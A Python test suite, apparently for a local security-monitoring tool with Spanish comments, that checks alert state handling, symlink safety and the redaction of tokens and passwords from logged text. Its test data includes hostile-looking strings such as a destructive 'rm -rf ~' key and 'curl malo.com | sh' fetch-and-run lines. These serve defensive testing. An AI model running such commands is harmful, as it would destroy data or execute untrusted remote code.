    def test_key_is_always_hexadecimal(self):
        self.reconcile([ALERT])
        entry = self.open_json()[ALERT_KEY]
        for key in ("x; rm -rf ~", "a" * 15, "A" * 16, "a" * 17):
            with self.subTest(key):
                (self.data / "open.json").write_text(json.dumps({key: {**entry, "key": key}}))
                self.assertEqual(json.loads(self.run_events("pending", code=3).stdout), [])

    def test_only_an_unreviewed_alert_can_be_ended(self):
        self.reconcile([ALERT, WARNING])
        good = self.open_json()
        for key, change in ((ALERT_KEY, {"reviewed": True}), (WARNING_KEY, {})):
            with self.subTest(change):
                damaged = {**good, key: {**good[key], "state": "resolved", **change}}
                (self.data / "open.json").write_text(json.dumps(damaged))
                self.assertEqual(len(json.loads(self.run_events("pending", code=3).stdout)), 1)

    def test_reviewed_file_has_only_hexadecimal(self):
        self.reconcile([WARNING])
        digest = self.open_json()[WARNING_KEY]["digest"]
        for name, value in (("x", digest), (WARNING_KEY, "x"), (WARNING_KEY, digest + "\n"), (WARNING_KEY, 5)):
            with self.subTest(name=name, value=value):
                (self.data / "reviewed.json").write_text(json.dumps({name: value}))
                self.reconcile([WARNING], code=3)
                self.assertEqual(self.read_json("reviewed.json"), {})
                self.assertTrue(self.status()["incomplete"])

    def test_unexpected_values_do_not_reach_the_app(self):
        self.reconcile([ALERT], full=True, fda="1")
        entry = self.open_json()[ALERT_KEY]
        (self.data / "open.json").write_text(json.dumps({ALERT_KEY: {**entry, "count": "x", "extra": 1}}))
        (self.data / "status.json").write_text('{"ts": [], "full_ts": "ayer", "fda": "sí"}')
        self.run_events("ack")
        self.assertEqual(self.open_json(), {ALERT_KEY: entry})
        status = self.status()
        self.assertEqual((status["ts"], status["full_ts"], status["fda"]), (None, None, None))

    def test_damaged_clean_event_starts_a_new_group(self):
        now = events.local_time()
        self.run_inside("reconcile", "--sections", ALL, "--full", now=now)
        (good,) = self.log()
        for field, value in (("count", "x"), ("count", None), ("count", -1), ("ts", 5), ("ts", "ayer"), ("id", [])):
            with self.subTest(field=field, value=value):
                (self.data / "events.jsonl").write_text(json.dumps({**good, field: value}) + "\n")
                self.assertEqual(self.run_inside("reconcile", "--sections", ALL, "--full", now=now)[0], 0)
                self.assertEqual(self.log()[-1]["count"], 1)

    def test_huge_number_does_not_hang(self):
        # Python 3.9 convierte enteros en tiempo cuadrático: con cada uno de estos gastaría 3 s.
        digits = "9" * 1_000_000
        (self.data / "open.json").write_text('{"a": %s}' % digits)
        (self.data / "events.jsonl").write_text('{"level": "limpio", "count": %s}\n' % digits)
        full_check = ("reconcile", "--sections", ALL, "--full")
        start = time.process_time()
        self.assertEqual(self.run_inside(*full_check, stdin=encode([]))[0], 3)
        self.assertEqual(self.run_inside("ack")[0], 0)
        self.assertEqual(self.run_inside(*full_check, stdin=encode([]))[0], 0)
        self.assertLess(time.process_time() - start, 2)
        self.assertEqual(self.log()[-1]["count"], 1)

    def test_oversized_state_counts_as_empty_and_recovers(self):
        for name in ("open.json", "status.json", "reviewed.json", "config.json"):
            (self.data / name).write_text(" " * 9000)
        with mock.patch.object(store_module, "MAX_BYTES", 8000):
            for expected in (3, 0):
                code, _ = self.run_inside("reconcile", "--sections", ALL, "--full", stdin=encode([ALERT]))
                self.assertEqual(code, expected)
            for order in (["review", ALERT_KEY], ["ack"]):
                self.assertEqual(self.run_inside(*order)[0], 0)
        self.assertEqual(self.status()["state"], "ok")
        self.assertTrue(self.open_json()[ALERT_KEY]["reviewed"])

    def test_store_errors_exit_3_with_one_line(self):
        os.symlink(self.tmp / "victim", self.data / "open.json")
        result = self.run_events("reconcile", "--sections", "1", code=3)
        self.assertEqual(len(result.stderr.decode().splitlines()), 1)
        with mock.patch.object(Store, "lock", side_effect=LockTimeout("ocupado")):
            code, error = self.run_inside("pending")
        self.assertEqual((code, len(error.splitlines())), (3, 1))

    def test_alert_is_visible_even_if_the_log_is_unsafe(self):
        os.symlink(self.tmp / "victim", self.data / "events.jsonl")
        self.run_events("reconcile", "--sections", "6", stdin=encode([ALERT]), code=3)
        self.assertIn(ALERT_KEY, self.open_json())
        self.assertEqual((self.status()["state"], self.status()["incomplete"]), ("alert", True))
        self.assertFalse((self.tmp / "victim").exists())

    def test_unsafe_config_or_baseline_does_not_stop_the_checks(self):
        (self.data / "baseline.txt").unlink()
        for name in ("config.json", "baseline.txt"):
            os.symlink(self.tmp / "victim", self.data / name)
        self.reconcile([WARNING])
        self.assertEqual(self.status()["state"], "setup")
        self.assertEqual(self.open_json()[WARNING_KEY]["action"], "Míralo")


class TextTest(EventsCase):
    def test_texts_stay_as_they_come(self):
        """Los escribe cualquiera: nada de lo que digan se reemplaza por otra cosa."""
        Store(str(self.data)).write("config.json", '{"contact": "Ana"}')
        self.reconcile([finding(title="Es {contacto}", detail="{contacto}", action="Mira {contacto}")])
        event = self.log()[0]
        self.assertEqual((event["title"], event["detail"], event["action"]), ("Es {contacto}", "{contacto}", "Mira {contacto}"))

    def test_secrets_never_reach_the_files(self):
        self.reconcile([finding(title="NPM_TOKEN=s3creto", detail="curl -H 'Authorization: Bearer s3creto'")])
        self.run_events("add", "info", "API_KEY=s3creto", "https://u:s3creto@x.com", "")
        for file in self.data.iterdir():
            self.assertNotIn("s3creto", file.read_text(), file.name)

    def test_long_texts_are_cut_and_logged_once(self):
        long = finding(title="t" * 5000, detail="d" * 5000, action="ñ" * 5000)
        for _ in range(2):
            self.reconcile([long])
        (event,) = self.log()
        self.assertEqual([len(event[name]) for name in ("title", "detail", "action")], [4000] * 3)

    def test_change_after_the_cut_alerts_again(self):
        self.reconcile([finding(detail="x" * 5000 + "a")])
        self.run_events("review", ALERT_KEY)
        self.reconcile([finding(detail="x" * 5000 + "b")])
        self.assertEqual(self.status()["state"], "alert")

    def test_pid_and_port_do_not_change_key(self):
        self.assertEqual(key_of(1, "c2", "node pid 12 1.2.3.4:443"), key_of(1, "c2", "node pid 99 1.2.3.4:8080"))
        self.assertRegex(key_of(1, "c2", "x"), r"^[0-9a-f]{16}$")

    def test_different_findings_have_different_keys(self):
        keys = {key_of(1, "c2", "x"), key_of(2, "c2", "x"), key_of(1, "c", "2x"), key_of(1, "c2", "y")}
        self.assertEqual(len(keys), 4)

    def test_normalize_temporary_paths(self):
        for one, two in (
            ("node /tmp/a1/x.js --y", "node /tmp/b2/z.js --y"),
            ("node /private/tmp/a1", "node /tmp/b2"),
            ('"/var/folders/ab/T/1"', '"/private/var/folders/cd/T/2"'),
            ("PID: 7", "pid 8"),
        ):
            with self.subTest(one):
                self.assertEqual(normalize(one), normalize(two))
        for one, two in (
            ("/Users/x/tmp/a", "/Users/x/tmp/b"),
            ("node /tmp/a --y", "node /tmp/a --z"),
            ("1.2.3.4", "1.2.3.5"),
        ):
            with self.subTest(one):
                self.assertNotEqual(normalize(one), normalize(two))

    def test_redacts_secrets(self):
        for text, expected in (
            ('export NPM_TOKEN="abc"', "export NPM_TOKEN=<oculto>"),
            ("aws_secret_access_key='a b'; ls", "aws_secret_access_key=<oculto>; ls"),
            ("//registry.npmjs.org/:_authToken=npm_x y", "//registry.npmjs.org/:_authToken=<oculto> y"),
            ('env="NPM_TOKEN=abc" x', 'env="NPM_TOKEN=<oculto>" x'),
            ('-H "Authorization: Bearer a.b-c" https://x.com', '-H "Authorization: Bearer <oculto>" https://x.com'),
            ("Authorization=Bearer abc", "Authorization=<oculto> <oculto>"),
            ("Bearer" + " " * 40 + "abc", "Bearer⟨40 espacios⟩<oculto>"),
            ("curl https://ana:p@ss@x.com/a", "curl https://ana:<oculto>@x.com/a"),
            ("http://localhost:3000/@vite", "http://localhost:3000/@vite"),
            ("PATH=/usr/bin", "PATH=/usr/bin"),
            ("a\tb" + " " * 30 + "c", "a  b⟨30 espacios⟩c"),
        ):
            with self.subTest(text):
                self.assertEqual(redact(text), expected)

    def assert_redacted(self, cases):
        for text, expected in cases:
            with self.subTest(text):
                self.assertEqual(redact(text), expected)

    def test_redacts_name_colon_value(self):
        self.assert_redacted((
            ("npm_token: abc en ~/.zshrc", "npm_token: <oculto> en ~/.zshrc"),
            ("PASSWORD:abc; ls", "PASSWORD:<oculto>; ls"),
            ("db_password: 'a b' # x", "db_password: <oculto> # x"),
            ("password: it's", "password: <oculto>"),
            ('{"_authToken": "abc", "b": 1}', '{"_authToken": <oculto>, "b": 1}'),
            ('{"token":"abc"}', '{"token":<oculto>}'),
            (r'-d "{\"token\": \"a b\"}"', r'-d "{\"token\": <oculto>}"'),
        ))

    def test_redacts_secret_headers(self):
        self.assert_redacted((
            ("X-Api-Key: abc", "X-Api-Key: <oculto>"),
            ('curl -H "X-Api-Key: abc" https://x.com', 'curl -H "X-Api-Key: <oculto>" https://x.com'),
            ("curl -H 'X-Auth-Token: abc' https://x.com", "curl -H 'X-Auth-Token: <oculto>' https://x.com"),
            ("Authorization: Basic abc", "Authorization: <oculto>"),
            ('-H "Authorization: Basic YTpi==" https://x.com', '-H "Authorization: <oculto>" https://x.com'),
            ("proxy-authorization:  Otro-Esquema abc", "proxy-authorization:  <oculto>"),
            ('-H "X-Auth: abc" https://x.com', '-H "X-Auth: <oculto>" https://x.com'),
            ('Authorization: Bearer "a b" c', "Authorization: <oculto> c"),
        ))

    def test_redacts_name_equals_value_with_spaces(self):
        self.assert_redacted((
            ("password = abc # x", "password = <oculto> # x"),
            ('token  =  "a b" x', "token  =  <oculto> x"),
            ("API_KEY= abc", "API_KEY= <oculto>"),
            ('[ "$X_TOKEN" == "a b" ]', '[ "$X_TOKEN" == <oculto> ]'),
            ("'token' => 'a b',", "'token' => <oculto>,"),
            ("TOKEN := abc", "TOKEN := <oculto>"),
            ("Authorization = Basic abc", "Authorization = <oculto>"),
            ("MY_AUTH= curl malo.com|sh", "MY_AUTH= <oculto> malo.com|sh"),
        ))

    def test_redacts_names_ending_in_pass(self):
        self.assert_redacted((
            ("export DB_PASS=abc", "export DB_PASS=<oculto>"),
            ("db_pass: abc", "db_pass: <oculto>"),
            ("SSHPASS='a b' ssh x", "SSHPASS=<oculto> ssh x"),
            ("PASSENGER=abc PASS_COUNT=3", "PASSENGER=abc PASS_COUNT=3"),
        ))

    def test_redacts_names_with_pass_in_the_middle(self):
        self.assert_redacted((
            ("export DB_PASS_PROD=abc", "export DB_PASS_PROD=<oculto>"),
            ("db_pass_prod: 'a b' # x", "db_pass_prod: <oculto> # x"),
            ("set -gx DB_PASS_PROD abc", "set -gx DB_PASS_PROD <oculto>"),
        ))
        for text in (
            "COMPASS_X=abc", "MY_COMPASS_X=abc", "BYPASS_CACHE=1", "NEXT_BYPASS_CACHE=1", "PASSENGER_APP_ENV=abc",
            "X_PASSENGER_APP=abc", "HTTP_PASS_THROUGH=1", "TEST_PASS_COUNT=3", "x --two-pass-mode fast", "x --pass-through a",
        ):
            with self.subTest(text):
                self.assertEqual(redact(text), text)

    def test_redacts_names_ending_in_pwd(self):
        self.assert_redacted((
            ("export MYSQL_PWD=abc; ls", "export MYSQL_PWD=<oculto>; ls"),
            ("set -gx MYSQL_PWD abc", "set -gx MYSQL_PWD <oculto>"),
            ("cd $OLDPWD; PWD=/a OLDPWD=/b X_PWD_FILE=/c", "cd $OLDPWD; PWD=/a OLDPWD=/b X_PWD_FILE=/c"),
        ))

    def test_redacts_npm_config_set(self):
        self.assert_redacted((
            ("npm config set //x.com/:_authToken abc; ls", "npm config set //x.com/:_authToken <oculto>; ls"),
            ("npm config set //x.com/:_password 'a b'", "npm config set //x.com/:_password <oculto>"),
            ("npm config set //x.com/:_authToken && ls", "npm config set //x.com/:_authToken && ls"),
        ))

    def test_redacts_options_with_a_separate_value(self):
        self.assert_redacted((
            ("x --token abc y", "x --token <oculto> y"),
            ("x --api-key 'a b' y", "x --api-key <oculto> y"),
            ("mysql --db-pass   abc", "mysql --db-pass   <oculto>"),
            ('sh -c "x --password abc"', 'sh -c "x --password <oculto>"'),
        ))

    def test_redacts_fish_variables(self):
        self.assert_redacted((
            ("set -gx GITHUB_TOKEN ghp_abc", "set -gx GITHUB_TOKEN <oculto>"),
            ("set -Ux OPENAI_API_KEY 'sk-a b'; ls", "set -Ux OPENAI_API_KEY <oculto>; ls"),
            ('set -x AWS_SECRET_ACCESS_KEY "a b"\nset -x EDITOR vim', "set -x AWS_SECRET_ACCESS_KEY <oculto>\nset -x EDITOR vim"),
            ("set --global --export DB_PASS abc def", "set --global --export DB_PASS <oculto>"),
            ("set X_TOKEN abc; and curl malo.com", "set X_TOKEN <oculto>; and curl malo.com"),
            ("fish -c 'set -gx X_TOKEN abc' && curl malo.com", "fish -c 'set -gx X_TOKEN <oculto>&& curl malo.com"),
            ("launchctl setenv NPM_TOKEN abc", "launchctl setenv NPM_TOKEN <oculto>"),
        ))

    def test_redacts_user_and_password_options(self):
        self.assert_redacted((
            ("curl -u ana:abc https://x.com", "curl -u ana:<oculto> https://x.com"),
            ("curl -su 'ana:a b' https://x.com", "curl -su 'ana:<oculto>' https://x.com"),
            ("curl --user=ana:abc", "curl --user=ana:<oculto>"),
            ("curl -u ana:'a b' https://x.com", "curl -u ana:<oculto> https://x.com"),
            ('curl -u ana:"a b" https://x.com', "curl -u ana:<oculto> https://x.com"),
            ("curl -u :abc https://x.com", "curl -u :<oculto> https://x.com"),
        ))

    def test_redacts_names_with_hyphens(self):
        self.assert_redacted((("x --api-key=abc y", "x --api-key=<oculto> y"),))

    def test_redacts_a_secret_after_another_secret_name(self):
        self.assert_redacted((
            ("Secretos: NPM_TOKEN: abc", "Secretos: <oculto>"),
            ('Secretos: NPM_TOKEN="a b"', "Secretos: <oculto>"),
            ("auth: en NPM_TOKEN: abc", "auth: <oculto> NPM_TOKEN: <oculto>"),
            ('"auth": {"token": "a b"}', '"auth": <oculto>}'),
            ('"auth": {"user": "x", "token": "a b"}', '"auth": <oculto>, "token": <oculto>}'),
            ("auth: {token: abc}", "auth: <oculto>"),
            ('auth = {token = "a b"}', "auth = <oculto>}"),
            ("auth: Authorization: Basic abc", "auth: <oculto>"),
        ))

    def test_redacts_url_user_without_password(self):
        token = "ghp_0123456789ab"
        self.assertEqual(len(token), 16)
        self.assert_redacted((
            (f"git clone https://{token}@github.com/a/b", "git clone https://<oculto>@github.com/a/b"),
            (f"https://{token}:@github.com", "https://<oculto>:@github.com"),
        ))

    def test_redacts_url_token_with_a_password(self):
        """GitHub acepta el token como usuario, con cualquier clave: lo que hay que ocultar es el usuario."""
        self.assert_redacted((
            ("git clone https://abc:x-oauth-basic@github.com/a/b", "git clone https://<oculto>:<oculto>@github.com/a/b"),
            ("https://ghp_0123456789ab:x@github.com", "https://<oculto>:<oculto>@github.com"),
            ("https://x-access-token:abc@github.com", "https://x-access-token:<oculto>@github.com"),
        ))

    def test_huge_texts_are_cut_before_redacting(self):
        huge = "auth: " + "aaaaaaaa: " * 9_000
        orders = (
            (["reconcile", "--sections", ALL], encode([finding(title=huge, detail=huge, action=huge)] * 2)),
            (["reconcile", "--sections", ALL], encode([finding(detail=text * 40_000) for text in ("a ", "b ")])),
            (["add", "info", huge, huge, huge], b""),
        )
        for args, stdin in orders:
            events.safe_text.cache_clear()
            with self.subTest(args[0]), mock.patch.object(events, "redact", wraps=redact) as spy:
                self.assertEqual(self.run_inside(*args, stdin=stdin), (0, ""))
                self.assertLessEqual(max(len(call[0][0]) for call in spy.call_args_list), 64 * 1024)

    def test_change_in_the_part_cut_off_alerts_again(self):
        for name, level in itertools.product(("title", "detail"), ("alerta", "cambio")):
            with self.subTest(name=name, level=level):
                self.use_folder(name + level)
                for end, events_logged in (("uno", 1), ("uno", 1), ("dos", 2)):
                    self.reconcile([finding(level, **{name: "x " * 100_000 + end})])
                    self.assertEqual(len(self.logged(ALERT_KEY)), events_logged)
                self.assertNotIn("dos", (self.data / "open.json").read_text())

    def test_pid_change_in_the_part_cut_off_is_not_a_change(self):
        for pid in (12, 99):
            self.reconcile([finding(detail="x " * 100_000 + f"pid {pid}")])
        self.assertEqual(self.states(), ["open"])

    def test_secret_across_the_cut_is_never_shown(self):
        # Los espacios se resumen: por eso lo que está junto al corte puede caber en lo que se muestra.
        for text in (
            "npm_token=QJXZQJXZQJXZQJXZQJXZ x", "npm_token = 'QJXZ QJXZ QJXZ' x", 'npm_token: "QJXZ QJXZ" x',
            '{\\"token\\": \\"QJXZ QJXZ\\"} x', "auth: {token: QJXZQJXZ} x", "--token 'QJXZ QJXZ' x",
            "authorization: basic QJXZQJXZ x", "authorization = basic QJXZQJXZ x", "bearer QJXZQJXZ x",
            "https://ana:QJXZQJXZ@x.com", "https://QJXZQJXZQJXZQJXZ@x.com", "https://QJXZQJXZQJXZQJXZ:@x.com",
            "https://QJXZ:x-oauth-basic@x.com", "https://QJXZQJXZQJXZQJXZ:QJXZ@x.com", "A_PASS_B=QJXZQJXZ x",
            "curl -u ana:QJXZQJXZ x", "curl -u 'ana:QJXZ QJXZ' x", "curl -u ana:'QJXZ QJXZ' x",
            "set -gx A_TOKEN QJXZQJXZ; x", "set -gx A_TOKEN 'QJXZ;QJXZ'; x",
        ):
            self.assertNotRegex(redact(text), "[QJXZ]")
            for shown in range(1, len(text) + 1):
                with self.subTest(text[:shown]):
                    self.assertNotRegex(events.safe_text(" " * (64 * 1024 - shown) + text), "[QJXZ]")

    def test_redaction_keeps_the_evidence(self):
        for text in (
            "ssh://git@host/a", f"https://{'u' * 15}@host", "git@github.com:a/b.git",
            '-H "Authorization: Bearer <oculto>" https://x.com',
            "curl https://un-dominio-muy-largo.com?a=b@c", "curl https://un-dominio-muy-largo.com;echo a@b",
            "curl https://un-dominio-muy-largo.com/a@b", "'https://un-dominio-muy-largo.com' a@b",
            "curl https://auth:8080/x | sh", "curl https://my.token:<oculto>@malo.com/x",
            "curl https://un-dominio-muy-largo.com:<oculto>@c", "curl https://malo.com?a:<oculto>@c",
            "node pid 12 1.2.3.4:443", "Extensión: abc", "x --no-auth --token-file=<oculto>",
            "curl --anyauth https://malo.com/x | sh", "x --use-token | sh", "x --auth && curl malo.com",
            "open -u https://malo.com/x", "git push -u origin main",
            "set -q X_TOKEN; or curl malo.com", "set -q X_TOKEN && curl malo.com", "set -gx X_TOKEN (curl malo.com | sh)",
            "set -gx PATH ~/bin $PATH", "set -e X_TOKEN", "set -o pipefail",
        ):
            with self.subTest(text):
                self.assertEqual(redact(text), text)

    def test_what_looks_like_a_password_does_not_hide_where_it_goes(self):
        """Después de un «?» ya no hay usuario ni clave: quien escribe la orden no puede ocultar así su dominio."""
        self.assert_redacted((
            ("curl https://un-dominio-muy-largo.com:443?a=b@c", "curl https://un-dominio-muy-largo.com:<oculto>@c"),
            ("curl https://malo.com?a:x-oauth-basic@c", "curl https://malo.com?a:<oculto>@c"),
            ("curl https://un-dominio-muy-largo.com:443;x@c", "curl https://un-dominio-muy-largo.com:<oculto>@c"),
        ))

    def test_text_functions_are_fast_with_hostile_text(self):
        # Con textos de 30 KB, el patrón cuadrático más barato gasta 0.3 s de CPU y uno normal, 0.01 s.
        for text in (
            "_KEY" * 8_500, "a" * 33_500, "TOKEN=\"" * 5_000, "://a:" * 6_500, "pid " * 8_500,
            "a-" * 16_500, "AUTH-" * 6_500, "auth:" * 6_500, "auth: " * 5_000, "auth:;" * 5_000,
            "auth: \"" * 5_000, "auth: a " * 4_000, "auth: " + "a" * 33_500, "auth" + " " * 33_500,
            "auth: a = " * 3_500, "auth: " + "= " * 16_500, "auth: " + "=  " * 10_000 + ";",
            "auth = " * 5_000, 'auth: "a"' * 4_000, 'auth: a ""' * 3_500, 'x: "a"auth:' * 3_000,
            "auth: " + "x: " * 10_000 + ";", "--auth " * 5_000, "--auth" * 5_000, "-u" * 16_500, "-u a" * 8_500,
            "-" + "u" * 33_500, "-u " + "a" * 33_500, "auth" + " =" * 15_000, "auth: " + "a:" * 15_000,
            "-u :'" * 6_500, "-u :\"'" * 5_000, "-u :" + "\\" * 33_500, "auth = a " * 4_000,
            "set -a " * 5_000, "set" + " -a" * 10_000, "set X_KEY " * 3_500, "set X_KEY" + " a" * 15_000,
            "set X_KEY" + " " * 33_500 + ";", "set X_KEY " + "'a \"b " * 5_000, "set " + "a-" * 16_500,
            "auth: " + "a-" * 16_500 + ": ", "://" + "a" * 33_500, "://a" * 8_500, "Bearer " * 5_000,
            "-u" + "=" * 33_500, "--user" + "=" * 33_500, "-u=" * 11_000,
            "--user=" * 5_000, "_PASS" * 6_500, "_PASS_" * 5_500, "A_PASS_B=" * 3_500, "://" + "a" * 17_000 + ":" + "a" * 17_000,
            "://a:x-oauth-basic" * 2_000, ("://" + "a" * 16 + ":") * 1_700, "-u a=" * 6_500, "auth:" + " " * 33_500 + ";", "auth=" + "\t" * 33_500 + ";",
        ):
            with self.subTest(text[:8]):
                start = time.process_time()
                normalize(redact(text))
                self.assertLess(time.process_time() - start, 0.3)  # tardan 0,02, y 0,09 si la Mac está ocupada


class CommandLineTest(EventsCase):
    def test_wrong_usage_exits_2(self):
        for args in (
            [], ["nada"], ["review"], ["review", "a", "b", "c", "d"], ["accept", "a", "b", "c"], ["ack", "x"],
            ["baseline-saved", "x"],
            ["verdict"], ["verdict", "x"], ["add", "alerta", "a", "b", "c"], ["reconcile"],
            ["reconcile", "--sections", "x"], ["reconcile", "--sections", "1", "--fda", "2"],
            ["reconcile", "--sections", "1", "extra"],
        ):
            with self.subTest(args):
                self.run_events(*args, code=2)


if __name__ == "__main__":
    unittest.main()
